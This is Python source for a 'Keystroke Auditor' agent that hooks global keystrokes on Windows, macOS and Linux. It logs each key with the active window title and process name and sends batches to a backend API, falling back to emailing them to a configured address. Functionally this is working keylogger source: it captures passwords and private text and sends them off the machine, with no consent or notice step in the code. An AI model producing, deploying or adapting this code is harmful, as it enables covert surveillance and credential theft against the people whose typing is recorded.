#!/usr/bin/env python3
"""
Keystroke Auditor — Desktop Agent (Cross-Platform)
===================================================
Captures global keystrokes and sends them to the SaaS backend
in batches. Falls back to email if the API is unreachable.

Supported platforms: Windows (pywinhook), macOS (Quartz), Linux (xlib)
"""
import json
import logging
import os
import platform
import queue
import sys
import threading
import time
import uuid
from datetime import datetime, timezone
from typing import Optional

import requests

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    datefmt="%Y-%m-%d %H:%M:%S",
)
logger = logging.getLogger("keystroke-agent")


# ──────────────────────────────────────────────
# Configuration
# ──────────────────────────────────────────────

class AgentConfig:
    """Load config from agent_config.json or environment variables."""

    def __init__(self, config_path: str = "agent_config.json"):
        with open(config_path) as f:
            cfg = json.load(f)

        self.api_base_url: str = cfg.get("api_base_url", os.getenv("KA_API_URL", "http://localhost:5000"))
        self.api_key: str = cfg.get("api_key", os.getenv("KA_API_KEY", ""))
        self.org_slug: str = cfg.get("org_slug", os.getenv("KA_ORG_SLUG", ""))
        self.owner_email: str = cfg.get("owner_email", os.getenv("KA_OWNER_EMAIL", ""))
        self.hostname: str = cfg.get("hostname", platform.node())
        self.batch_size: int = cfg.get("batch_size", 50)
        self.flush_interval: int = cfg.get("flush_interval_seconds", 10)
        self.idle_timeout: int = cfg.get("idle_timeout_minutes", 30)
        self.email_fallback: bool = cfg.get("email_fallback", True)
        self.smtp_server: str = cfg.get("smtp_server", "")
        self.smtp_port: int = cfg.get("smtp_port", 587)
        self.smtp_user: str = cfg.get("smtp_user", "")
        self.smtp_pass: str = cfg.get("smtp_pass", "")
        self.sender_email: str = cfg.get("sender_email", "agent@keystrokeauditor.com")


# ──────────────────────────────────────────────
# Keystroke capture — platform-specific
# ──────────────────────────────────────────────

class KeystrokeCapturer:
    """
    Platform-agnostic keystroke capturer.
    Dispatches to the appropriate backend based on OS.
    """

    def __init__(self, callback):
        self.callback = callback  # called with dict: {key, window_title, process_name, captured_at}
        self._listener = None
        self._running = False

    def start(self):
        system = platform.system()
        self._running = True

        if system == "Windows":
            self._start_windows()
        elif system == "Darwin":
            self._start_macos()
        elif system == "Linux":
            self._start_linux()
        else:
            raise RuntimeError(f"Unsupported platform: {system}")

    def stop(self):
        self._running = False

    def _start_windows(self):
        """Windows hook via pynput."""
        try:
            from pynput import keyboard
            import pygetwindow as gw
        except ImportError:
            logger.error("Windows: install pynput and pygetwindow: pip install pynput pygetwindow")
            raise

        def on_press(key):
            if not self._running:
                return False
            
            try:
                k = key.char
            except AttributeError:
                k = f"[{key}]"

            # Get active window title
            window_title = ""
            try:
                active_window = gw.getActiveWindow()
                if active_window:
                    window_title = active_window.title
            except Exception:
                pass

            self.callback({
                "key": k,
                "window_title": window_title,
                "process_name": "",
                "captured_at": datetime.now(timezone.utc).isoformat(),
            })

        with keyboard.Listener(on_press=on_press) as listener:
            logger.info("Windows keystroke hook active (via pynput)")
            listener.join()

    def _start_macos(self):
        """macOS hook via Quartz EventTap."""
        try:
            from AppKit import NSWorkspace
            import Quartz
        except ImportError:
            logger.error("macOS: requires PyObjC. Install: pip install pyobjc-framework-Quartz pyobjc-framework-AppKit")
            raise

        def tap_callback(proxy, event_type, event, refcon):
            if not self._running:
                return event

            key_code = Quartz.CGEventGetIntegerValueField(event, Quartz.kCGKeyboardEventKeycode)
            key_name = f"[{key_code}]"

            # Get active application
            active_app = NSWorkspace.sharedWorkspace().activeApplication()
            app_name = active_app.get("NSApplicationName", "")
            window_title = active_app.get("NSApplicationName", "")

            self.callback({
                "key": key_name,
                "window_title": window_title,
                "process_name": app_name,
                "captured_at": datetime.now(timezone.utc).isoformat(),
            })
            return event

        event_mask = (Quartz.CGEventMaskBit(Quartz.kCGEventKeyDown) |
                      Quartz.CGEventMaskBit(Quartz.kCGEventFlagsChanged))
        tap = Quartz.CGEventTapCreate(
            Quartz.kCGSessionEventTap,
            Quartz.kCGHeadInsertEventTap,
            Quartz.kCGEventTapOptionDefault,
            event_mask,
            tap_callback,
            None,
        )
        if tap is None:
            logger.error("macOS: EventTap creation failed. Run with accessibility permissions.")
            raise RuntimeError("EventTap creation failed")

        run_loop_source = Quartz.CFMachPortCreateRunLoopSource(None, tap, 0)
        Quartz.CFRunLoopAddSource(Quartz.CFRunLoopGetCurrent(), run_loop_source, Quartz.kCFRunLoopDefaultMode)
        Quartz.CGEventTapEnable(tap, True)
        logger.info("macOS keystroke EventTap active")
        Quartz.CFRunLoopRun()

    def _start_linux(self):
        """Linux hook via python-xlib."""
        try:
            from Xlib import X, display, XK
            from Xlib.ext import record
            from Xlib.protocol import rq
        except ImportError:
            logger.error("Linux: install python-xlib: pip install python-xlib")
            raise

        local_dpy = display.Display()
        record_dpy = display.Display()

        def lookup_keysym(keysym):
            for name in dir(XK):
                if name.startswith("XK_") and getattr(XK, name) == keysym:
                    return name[3:].lower()
            return f"[{keysym}]"

        def callback(reply):
            if not reply or reply.category != record.FromServer:
                return
            if reply.client_swapped:
                return
            if len(reply.data) < 24:
                return

            data = reply.data
            if data[1] not in (2, 3):  # KeyPress or KeyRelease
                return

            event = rq.EventField(None).parse_event(data, 0, None, None)
            if event is None or event.type not in (X.KeyPress, X.KeyRelease):
                return

            keysym = local_dpy.keycode_to_keysym(event.detail, 0)
            key_name = lookup_keysym(keysym) if keysym else f"[{event.detail}]"

            # Get active window title
            try:
                window = local_dpy.get_input_focus().focus
                wm_name = window.get_wm_name() or ""
                wm_class = window.get_wm_class() or ("", "")
            except Exception:
                wm_name = ""
                wm_class = ("", "")

            self.callback({
                "key": key_name,
                "window_title": wm_name,
                "process_name": wm_class[1] if wm_class and len(wm_class) > 1 else "",
                "captured_at": datetime.now(timezone.utc).isoformat(),
            })

        ctx = record_dpy.record_create_context(
            0,
            [record.AllClients],
            [{
                "core_requests": (0, 0),
                "core_replies": (0, 0),
                "ext_requests": (0, 0, 0, 0),
                "ext_replies": (0, 0, 0, 0),
                "delivered_events": (0, 0),
                "device_events": (X.KeyPressMask, X.ButtonPressMask),
                "errors": (0, 0),
                "client_started": False,
                "client_died": False,
            }],
        )

        record_dpy.record_enable_context(ctx, callback)
        record_dpy.record_free_context(ctx)
        logger.info("Linux keystroke hook active via XRecord")


# ──────────────────────────────────────────────
# Agent main
# ──────────────────────────────────────────────

class KeystrokeAgent:
    """
    Orchestrates the capture → batch → send pipeline.
    """

    def __init__(self, config: AgentConfig):
        self.config = config
        self.agent_id = str(uuid.uuid4())
        self.session_id: Optional[str] = None

        self._buffer: list[dict] = []
        self._buffer_lock = threading.Lock()
        self._running = False
        self._last_activity = time.time()

        # Session URL
        self.api_url = config.api_base_url.rstrip("/")

    # ── Event callback from capturer ──

    def _on_keystroke(self, stroke: dict):
        with self._buffer_lock:
            self._buffer.append(stroke)
        self._last_activity = time.time()

        # Flush if buffer exceeds batch size
        with self._buffer_lock:
            if len(self._buffer) >= self.config.batch_size:
                self._flush()

    # ── Flush buffer to backend ──

    def _flush(self):
        """Send buffered strokes to the API, fall back to email if unreachable."""
        with self._buffer_lock:
            if not self._buffer:
                return
            batch = self._buffer[:]
            self._buffer.clear()

        if not self.session_id:
            logger.warning("No active session — dropping %d strokes", len(batch))
            return

        payload = {
            "session_id": self.session_id,
            "strokes": batch,
        }

        headers = {
            "X-API-Key": self.config.api_key,
            "Content-Type": "application/json",
        }

        try:
            resp = requests.post(
                f"{self.api_url}/api/agent/logs",
                json=payload,
                headers=headers,
                timeout=10,
            )
            if resp.status_code in (200, 201):
                logger.debug("Flushed %d strokes OK", len(batch))
            else:
                logger.warning("API returned %d: %s", resp.status_code, resp.text[:200])
                if self.config.email_fallback:
                    self._email_fallback(batch)
        except requests.RequestException as exc:
            logger.error("API unreachable: %s", exc)
            if self.config.email_fallback:
                self._email_fallback(batch)

    def _email_fallback(self, strokes: list[dict]):
        """Send strokes via email when API is down."""
        if not self.config.smtp_server:
            logger.warning("No SMTP configured for fallback — dropping %d strokes", len(strokes))
            return

        import smtplib
        from email.mime.text import MIMEText

        body = json.dumps({
            "agent_id": self.agent_id,
            "hostname": self.config.hostname,
            "session_id": self.session_id,
            "strokes": strokes,
        }, indent=2)

        msg = MIMEText(body)
        msg["Subject"] = f"Keystroke Fallback — {self.config.hostname} — {len(strokes)} strokes"
        msg["From"] = self.config.sender_email
        msg["To"] = self.config.owner_email

        try:
            with smtplib.SMTP(self.config.smtp_server, self.config.smtp_port) as server:
                server.starttls()
                server.login(self.config.smtp_user, self.config.smtp_pass)
                server.send_message(msg)
            logger.info("Email fallback sent %d strokes to %s", len(strokes), self.config.owner_email)
        except Exception as exc:
            logger.error("Email fallback failed: %s", exc)

    # ── Session management ──

    def _start_session(self) -> bool:
        """Start a new monitoring session via the API."""
        headers = {
            "X-API-Key": self.config.api_key,
            "Content-Type": "application/json",
        }
        payload = {
            "agent_id": self.agent_id,
            "hostname": self.config.hostname,
            "os_platform": f"{platform.system()} {platform.release()}",
            "metadata": {
                "python_version": sys.version,
                "agent_version": "1.0.0",
            },
        }

        try:
            resp = requests.post(
                f"{self.api_url}/api/agent/session/start",
                json=payload,
                headers=headers,
                timeout=10,
            )
            if resp.status_code == 201:
                data = resp.json()
                self.session_id = data["session_id"]
                logger.info("Session started: %s", self.session_id)
                return True
            logger.error("Failed to start session: %d %s", resp.status_code, resp.text)
            return False
        except requests.RequestException as exc:
            logger.error("Cannot reach API to start session: %s", exc)
            return False

    def _stop_session(self):
        """Stop the current session."""
        if not self.session_id:
            return

        headers = {"X-API-Key": self.config.api_key}
        try:
            resp = requests.post(
                f"{self.api_url}/api/agent/session/{self.session_id}/stop",
                headers=headers,
                timeout=10,
            )
            if resp.status_code == 200:
                logger.info("Session stopped: %s", self.session_id)
            else:
                logger.warning("Session stop returned %d", resp.status_code)
        except requests.RequestException as exc:
            logger.error("Failed to stop session: %s", exc)

        self.session_id = None

    def _heartbeat_loop(self):
        """Send periodic heartbeats to keep session alive."""
        while self._running:
            if self.session_id:
                headers = {"X-API-Key": self.config.api_key}
                try:
                    requests.post(
                        f"{self.api_url}/api/agent/session/{self.session_id}/heartbeat",
                        headers=headers,
                        timeout=5,
                    )
                except requests.RequestException:
                    pass
            time.sleep(30)

    def _flush_loop(self):
        """Periodic flush based on time interval."""
        while self._running:
            time.sleep(self.config.flush_interval)
            self._flush()

    def _idle_check_loop(self):
        """Auto-stop session if idle too long."""
        timeout_seconds = self.config.idle_timeout * 60
        while self._running:
            time.sleep(60)
            if self.session_id and (time.time() - self._last_activity > timeout_seconds):
                logger.info("Idle timeout reached — stopping session")
                self._flush()
                self._stop_session()

    # ── Run ──

    def run(self):
        """Main entry point. Starts capture, session, and background loops."""
        self._running = True

        # Start session
        if not self._start_session():
            logger.warning("Could not start API session — will retry in background")

        # Start keystroke capturer in a daemon thread
        capturer = KeystrokeCapturer(self._on_keystroke)
        capture_thread = threading.Thread(target=capturer.start, daemon=True)
        capture_thread.start()

        # Start background loops
        threads = [
            threading.Thread(target=self._heartbeat_loop, daemon=True),
            threading.Thread(target=self._flush_loop, daemon=True),
            threading.Thread(target=self._idle_check_loop, daemon=True),
        ]
        for t in threads:
            t.start()

        logger.info("Agent %s running on %s", self.agent_id, self.config.hostname)

        try:
            # Keep main thread alive
            while self._running:
                time.sleep(1)
        except KeyboardInterrupt:
            logger.info("Shutting down...")
        finally:
            self._running = False
            self._flush()
            self._stop_session()
            capturer.stop()
            logger.info("Agent stopped.")


# ──────────────────────────────────────────────
# CLI entry point
# ──────────────────────────────────────────────

if __name__ == "__main__":
    config_path = sys.argv[1] if len(sys.argv) > 1 else "agent_config.json"
    config = AgentConfig(config_path)
    agent = KeystrokeAgent(config)
    agent.run()